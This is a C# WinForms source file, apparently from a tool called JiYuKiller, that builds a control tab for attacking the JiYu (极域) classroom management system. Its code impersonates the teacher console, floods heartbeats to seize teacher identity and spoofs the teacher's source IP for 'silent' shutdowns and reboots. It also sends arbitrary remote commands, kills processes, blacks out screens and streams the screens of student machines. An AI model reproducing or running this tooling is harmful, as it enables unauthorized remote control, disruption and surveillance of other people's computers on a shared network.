using System.Net;
using JiYuKiller.Core.JiYu;
using JiYuKiller.Core.Protocol;

namespace JiYuKiller.App;

public partial class MainForm
{
    private TextBox _teacherIpBox = null!;
    private FakeTeacherServer? _jy;
    private CancellationTokenSource? _jyAnnounceCts;
    private bool _jyOoncFlood;
    private ListView _jyStudentList = null!;
    private Dictionary<string, RemoteViewForm> _jyViews = new();
    private readonly List<JiYuScreenStream> _jyStreams = new();

    private TabPage BuildJiYuTab()
    {
        var page = new TabPage("④ 极域控制台");
        var top = new FlowLayoutPanel { Dock = DockStyle.Top, AutoSize = true, Padding = new Padding(6) };
        top.Controls.Add(new Label { Text = "伪装教师IP：", AutoSize = true, Padding = new Padding(0, 5, 0, 0) });
        _teacherIpBox = new TextBox { Width = 130, PlaceholderText = "如 192.168.1.100" };
        top.Controls.Add(_teacherIpBox);
        var btnStart = Btn2("启动假教师端(4705/5512)");
        var btnStop = Btn2("停止");
        var btnInfo = Btn2("请求学生信息");
        var btnOonc = new CheckBox { Text = "抢教师身份（OONC 心跳洪泛）", AutoSize = true, Padding = new Padding(6, 4, 0, 0) };
        top.Controls.AddRange(new Control[] { btnStart, btnStop, btnInfo, btnOonc });

        var cmdBar = new FlowLayoutPanel { Dock = DockStyle.Top, AutoSize = true, Padding = new Padding(6) };
        var btnPower = Btn2("关机"); var btnReboot = Btn2("重启");
        var btnLock = Btn2("锁屏"); var btnUnlock = Btn2("解锁");
        var btnBlack = Btn2("黑屏"); var btnRestoreScreen = Btn2("恢复屏幕");
        var btnMsg = Btn2("弹消息"); var btnCmd = Btn2("执行命令");
        var btnView = Btn2("开启屏幕监控"); var btnCloseApps = Btn2("关闭应用");
        var btnExit = Btn2("退出学生端");
        cmdBar.Controls.AddRange(new Control[] { btnPower, btnReboot, btnLock, btnUnlock, btnBlack, btnRestoreScreen, btnMsg, btnCmd, btnView, btnCloseApps, btnExit });

        var messBar = new FlowLayoutPanel { Dock = DockStyle.Top, AutoSize = true, Padding = new Padding(6) };
        var btnWin = Btn2("窗口列表"); var btnProc = Btn2("进程列表");
        var btnKill = Btn2("杀进程(pid)"); var btnCloseWin = Btn2("关窗口(hwnd)");
        // 静默关机：不接触对方机器、不落文件，只伪造教师源 IP 发 UDP 指令
        var btnSilent = Btn2("▲ 静默关机(冒充教师IP)");
        var btnSilentReboot = Btn2("静默重启");
        var btnSniffTeacher = Btn2("被动嗅探教师机IP(15s)");
        messBar.Controls.AddRange(new Control[] { btnWin, btnProc, btnKill, btnCloseWin, btnSniffTeacher, btnSilent, btnSilentReboot });

        _jyStudentList = new ListView { Dock = DockStyle.Fill, View = View.Details, FullRowSelect = true, Font = new Font("Consolas", 9.5F) };
        _jyStudentList.Columns.Add("IP", 130); _jyStudentList.Columns.Add("事件", 90);
        _jyStudentList.Columns.Add("计算机名", 140); _jyStudentList.Columns.Add("用户", 120);
        _jyStudentList.Columns.Add("MAC", 150); _jyStudentList.Columns.Add("OS", 180);
        _jyStudentList.Columns.Add("首次发现", 140);

        page.Controls.Add(_jyStudentList);
        page.Controls.Add(messBar);
        page.Controls.Add(cmdBar);
        page.Controls.Add(top);

        btnStart.Click += (s, e) => StartJiYu();
        btnStop.Click += (s, e) => StopJiYu();
        btnInfo.Click += (s, e) => RequestInfo();
        btnOonc.CheckedChanged += (s, e) =>
        {
            _jyOoncFlood = btnOonc.Checked;
            Log(_jyOoncFlood ? "已开启 OONC 心跳洪泛（抢教师身份）" : "已关闭 OONC 心跳洪泛");
        };

        btnPower.Click += (s, e) => BulkCmd(JiYuPacket.CmdShutdown, "关机");
        btnReboot.Click += (s, e) => BulkCmd(JiYuPacket.CmdRestart, "重启");
        btnLock.Click += (s, e) => BulkCmd(JiYuPacket.CmdLockScreen, "锁屏");
        btnUnlock.Click += (s, e) => BulkCmd(JiYuPacket.CmdUnlockScreen, "解锁");
        btnCloseApps.Click += (s, e) => BulkCmd(JiYuPacket.CmdCloseApps, "关闭应用");
        btnExit.Click += (s, e) => BulkCmd(JiYuPacket.CmdExitStudent, "退出学生端");
        btnMsg.Click += (s, e) => BulkMessage();
        btnCmd.Click += (s, e) => BulkRemoteRun();
        btnBlack.Click += (s, e) => BulkBlack(true);
        btnRestoreScreen.Click += (s, e) => BulkBlack(false);
        btnView.Click += (s, e) => StartView();
        btnWin.Click += (s, e) => RequestLists(JiYuPacket.ReportWindows, "窗口");
        btnProc.Click += (s, e) => RequestLists(JiYuPacket.ReportProcesses, "进程");
        btnSniffTeacher.Click += async (s, e) => await SniffTeacherAsync();
        btnSilent.Click += async (s, e) => await SilentShutdownAsync(reboot: false);
        btnSilentReboot.Click += async (s, e) => await SilentShutdownAsync(reboot: true);
        btnKill.Click += (s, e) => KillByPid();
        btnCloseWin.Click += (s, e) => CloseByHwnd();
        return page;
    }

    private void RequestLists(uint rtype, string label)
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        if (rtype == JiYuPacket.ReportWindows) _jy.RequestWindows(ips);
        else _jy.RequestProcesses(ips);
        Log($"已向 {ips.Count} 台请求{label}列表（分片回复会记录到各学生）");
        _ = Task.Run(async () =>
        {
            await Task.Delay(2500);
            Ui(() =>
            {
                foreach (var ip in ips)
                {
                    if (!_jy.Students.TryGetValue(ip, out var rec)) continue;
                    var list = rtype == JiYuPacket.ReportWindows ? rec.Windows : rec.Processes;
                    Log($"[{ip}] {label}列表 {list.Count} 项:");
                    foreach (var (id, name) in list.Take(60))
                        Log($"   {(rtype == JiYuPacket.ReportWindows ? $"hwnd=0x{id:X8}" : $"pid={id}")}  {name}");
                }
            });
        });
    }

    /// <summary>被动嗅探教师机 IP：不发任何包，只听 4705 上的 OONC 心跳。</summary>
    private async Task SniffTeacherAsync()
    {
        Log("开始被动侦听 4705（15 秒），不会发出任何包…");
        try
        {
            var r = await SilentAttack.FindTeacherAsync(15, Log);
            foreach (var ip in r.Teachers)
            {
                if (_teacherIpBox.Text.Trim().Length == 0) _teacherIpBox.Text = ip;
                Log($"[嗅探] 教师机候选：{ip}");
            }
            foreach (var ip in r.Students) Log($"[嗅探] 学生机心跳：{ip}");
            if (r.Teachers.Count == 0) Log("[嗅探] 未发现教师机心跳（可能教师端未运行，或 4705 被本机假教师端占用）" + (r.Note.Length > 0 ? $"：{r.Note}" : ""));
        }
        catch (Exception ex) { Log("嗅探失败：" + ex.Message); }
    }

    /// <summary>静默关机：不接触对方机器，冒充教师源 IP 直接下发关机/重启。</summary>
    private async Task SilentShutdownAsync(bool reboot)
    {
        string teacherIp = _teacherIpBox.Text.Trim();
        if (teacherIp.Length == 0) { Log("请先填入教师机 IP（可点「被动嗅探教师机IP」自动获取）"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) { Log("没有目标：先启动假教师端收集学生，或在扫描页标记学生"); return; }

        Log($"== 静默{(reboot ? "重启" : "关机")}：冒充教师 {teacherIp} → {ips.Count} 台（不落文件、不装任何东西）==");
        var rc = await Task.Run(() => SilentAttack.ShutdownAll(teacherIp, ips, reboot, spoof: true, countdownSec: 5, log: Log));
        int ok = rc.Values.Count(v => v == 0);
        Log($"== 已发出 {ok}/{ips.Count} 条指令 ==");
        foreach (var kv in rc.Where(k => k.Value != 0)) Log($"   {kv.Key} 发送失败 rc={kv.Value}");
        if (ok == 0) Log("提示：伪造源 IP 需要「以管理员身份运行」；普通权限下只能在本机持有该 IP 时发送。");
    }

    private void KillByPid()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        var pidText = PromptText("杀进程", "输入要结束的进程 pid（先点「进程列表」查询）：");
        if (!uint.TryParse(pidText?.Trim(), out var pid)) { Log("pid 无效"); return; }
        foreach (var ip in ips) _jy.KillProcess(ip, pid);
        Log($"已向 {ips.Count} 台发送杀进程 pid={pid}（fire-and-forget，无确认）");
    }

    private void CloseByHwnd()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        var hwndText = PromptText("关窗口", "输入窗口句柄 hwnd（十六进制，先点「窗口列表」查询）：");
        if (!uint.TryParse(hwndText?.Trim().Replace("0x", ""), System.Globalization.NumberStyles.HexNumber, null, out var hwnd)) { Log("hwnd 无效"); return; }
        foreach (var ip in ips) _jy.CloseWindow(ip, hwnd);
        Log($"已向 {ips.Count} 台发送关窗口 hwnd=0x{hwnd:X8}");
    }

    private void StartJiYu()
    {
        StopJiYu();
        _jy = new FakeTeacherServer { TeacherIp = _teacherIpBox.Text.Trim() };
        _jy.OnLog += Log;
        _jy.OnDiscovery += (ip, why) => Ui(() =>
        {
            if (!_jy.Students.TryGetValue(ip, out var rec)) return;
            var existing = _jyStudentList.Items.Cast<ListViewItem>().FirstOrDefault(x => x.Text == ip);
            if (existing == null)
            {
                var item = new ListViewItem(ip);
                item.SubItems.Add(why); item.SubItems.Add(""); item.SubItems.Add("");
                item.SubItems.Add(""); item.SubItems.Add(""); item.SubItems.Add(rec.FirstSeen.ToString("HH:mm:ss"));
                _jyStudentList.Items.Add(item);
            }
            else existing.SubItems[1].Text = why;
        });
        try
        {
            _jy.Start();
            _jyAnnounceCts = new CancellationTokenSource();
            _ = Task.Run(async () =>
            {
                uint seq = 0;
                while (!_jyAnnounceCts.IsCancellationRequested)
                {
                    if (_jyOoncFlood)
                        await _jy.AnnounceAsync(++seq, _jyAnnounceCts.Token);
                    else
                        await Task.Delay(1500, _jyAnnounceCts.Token);
                }
            });
            Log($"假教师端已启动（组播 224.50.50.42:4705，会话 225.2.2.1:5512）");
        }
        catch (Exception ex) { Log($"启动失败（需管理员权限或端口被占）：{ex.Message}"); }
    }

    private void StopJiYu()
    {
        _jyAnnounceCts?.Cancel();
        _jyAnnounceCts = null;
        _jy?.Dispose();
        _jy = null;
        foreach (var s in _jyStreams) s.Dispose();
        _jyStreams.Clear();
        foreach (var v in _jyViews.Values) v.Close();
        _jyViews.Clear();
        Log("假教师端已停止");
    }

    private List<string> SelectedJY()
    {
        var list = _jyStudentList.SelectedItems.Cast<ListViewItem>().Select(x => x.Text).ToList();
        if (list.Count == 0 && _jy != null) list = _jy.Students.Keys.ToList();
        if (list.Count == 0) Log("学生列表为空：先启动假教师端等待学生上线，或选中行");
        return list;
    }

    private void BulkCmd(uint cmdId, string label)
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        _jy.SendCommandBulk(ips, cmdId);
        Log($"已向 {ips.Count} 台发送「{label}」指令（cmdId=0x{cmdId:X}）");
    }

    private void BulkMessage()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        var text = PromptText("发送消息", "要广播的消息内容：");
        if (string.IsNullOrEmpty(text)) return;
        // 教师 IP 未填时用假教师端的兜底值（本机局域网 IP）；旧代码直接传空串 → BuildMessage 抛 FormatException 崩 UI。
        var pkt = JiYuPacket.BuildMessage(_jy.TeacherIp, text);
        _jy.SendDmocBulk(ips, pkt);
        Log($"已向 {ips.Count} 台发送消息「{text}」");
    }

    private void BulkRemoteRun()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        var cmd = PromptText("执行命令", "要执行的程序路径（支持 cmd /c ...；支持 <SystemFilesDir> 等宏）：", "cmd /c echo hello");
        if (string.IsNullOrEmpty(cmd)) return;
        // 真实教师端 RemoteCmd.ini 里就是用宏写的命令，这里同样支持展开
        var expanded = CommandMacros.Expand(cmd);
        if (!string.Equals(expanded, cmd, StringComparison.Ordinal)) Log($"宏展开：{cmd} → {expanded}");
        _jy.SendCommandBulk(ips, JiYuPacket.CmdRemoteRun, expanded);
        Log($"已向 {ips.Count} 台发送执行命令「{expanded}」");
    }

    private void BulkBlack(bool start)
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        _jy.BlackScreenBulk(ips, start);
        Log($"已向 {ips.Count} 台发送{(start ? "黑屏" : "恢复屏幕")}指令");
    }

    private void RequestInfo()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        _jy.RequestStudentInfo(ips);
        Log($"已请求 {ips.Count} 台上报信息");
        // 收到 MESS 信息后更新列表
        _jy.OnDiscovery += (ip, why) => Ui(() =>
        {
            if (!_jy.Students.TryGetValue(ip, out var rec)) return;
            var item = _jyStudentList.Items.Cast<ListViewItem>().FirstOrDefault(x => x.Text == ip);
            if (item == null) return;
            item.SubItems[2].Text = rec.ComputerName;
            item.SubItems[3].Text = rec.UserName;
            item.SubItems[4].Text = rec.Mac;
            item.SubItems[5].Text = rec.OsName;
            item.SubItems[1].Text = why;
        });
    }

    private void StartView()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        foreach (var ip in SelectedJY())
        {
            var stream = new JiYuScreenStream(ip);
            // 同机自测（观看端与被观看端是同一块网卡）时，学生端会忽略源 IP==自身 IP 的 feature8；
            // 可用环境变量 JYK_VIEW_LOCAL_IP 指定本机另一地址（例如网卡上附加的别名 IP）作为观看端源地址。
            var localOverride = Environment.GetEnvironmentVariable("JYK_VIEW_LOCAL_IP");
            if (!string.IsNullOrWhiteSpace(localOverride)) stream.LocalIp = localOverride!.Trim();
            _jyStreams.Add(stream);
            var view = new RemoteViewForm($"{ip} 屏幕（UMSP 4806）", null);
            _jyViews[ip] = view;
            stream.OnJpegFrame += jpg => view.ShowJpeg(jpg);
            stream.OnH264Frame += h264 => view.ShowH264(h264);
            stream.OnLog += view.Log;
            _ = Task.Run(async () =>
            {
                if (await stream.ConnectAsync()) view.Log("已连接 4806，等待屏幕帧…");
                else view.Log("连接 4806 失败（目标可能未开监控通道）");
            });
            view.Show();
            Log($"已请求 {ip} 屏幕（UMSP）");
        }
    }

    private static string? PromptText(string title, string label, string def = "")
    {
        using var dlg = new Form { Text = title, Width = 480, Height = 220, StartPosition = FormStartPosition.CenterParent, FormBorderStyle = FormBorderStyle.FixedDialog, MaximizeBox = false, MinimizeBox = false };
        var lbl = new Label { Text = label, Left = 12, Top = 12, AutoSize = true };
        var box = new TextBox { Left = 12, Top = 36, Width = 440, Height = 80, Multiline = true, Text = def };
        var ok = new Button { Text = "确定", DialogResult = DialogResult.OK, Left = 290, Top = 140 };
        var cancel = new Button { Text = "取消", DialogResult = DialogResult.Cancel, Left = 370, Top = 140 };
        dlg.Controls.AddRange(new Control[] { lbl, box, ok, cancel });
        dlg.AcceptButton = ok; dlg.CancelButton = cancel;
        return dlg.ShowDialog() == DialogResult.OK ? box.Text : null;
    }
}
